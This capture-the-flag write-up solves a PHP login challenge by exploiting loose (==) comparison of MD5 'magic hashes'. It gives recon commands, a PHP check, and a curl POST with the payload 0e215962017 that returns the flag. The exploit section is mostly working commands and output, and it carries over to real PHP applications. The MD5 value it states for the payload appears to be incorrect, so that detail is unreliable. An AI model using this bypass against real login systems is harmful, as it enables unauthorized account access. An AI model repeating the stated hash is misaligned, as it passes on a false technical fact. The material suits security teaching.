# Php Login

*Challenge prompt: [question.md](question.md) - [screenshot](question.jpg)*


**Category:** web
**Service:** `http://34.14.161.157:8084`
**Flag:** `Shaastra{w0w_u_g03_y03r_a45w3r}`

> SHAASTRA LEGACY VAULT - Authentication Node v0.9.4. The status banner brags
> that encryption is MD5. Maybe that's not just a joke.

A single login form asking for an "Administrator Password". The challenge text
basically shouts MD5 at me, so I went looking for the classic PHP trap.

## Recon

View-source had a dev note and the banner:

```html
<!-- Dev Note: The system hash is currently set to figure it out. Need to update to bcrypt soon. -->
SYSTEM STATUS: ONLINE | ENCRYPTION: MD5 (DEPRECATED)
```

and the response header gave away the stack:

```bash
curl -sI http://34.14.161.157:8084/ | grep -i x-powered-by
# X-Powered-By: PHP/8.6.1
```

PHP + MD5 + a login check screams **loose comparison** (`==`) against the stored
hash. If the server does `md5($pw) == $stored` and the stored value is a
"magic hash" of the form `0e[digits]`, PHP juggles both sides to the number `0`
and any input whose MD5 is also `0e[digits]` compares equal.

## Magic hash

The well-known plaintext for this is `0e215962017` - its MD5 is
`0e8306150233...`, i.e. `0e` followed by digits only, so it juggles to `0`:

```bash
php -r 'var_dump(md5("0e215962017") == "0e000");'   # bool(true)
```

## Exploit

```bash
curl -s -X POST http://34.14.161.157:8084/ \
  --data-urlencode 'password=0e215962017'
```

```html
<div class="alert alert-success">
  Access Granted! Welcome back. Flag: Shaastra{w0w_u_g03_y03r_a45w3r}
</div>
```

One-liner in [`solve.sh`](solve.sh).

## Notes

- `password[]=x` throws a `TypeError` in `md5()` on PHP 8 - not needed here.
- The "figure it out" dev note is a red herring; the stored value is just a
  magic hash.
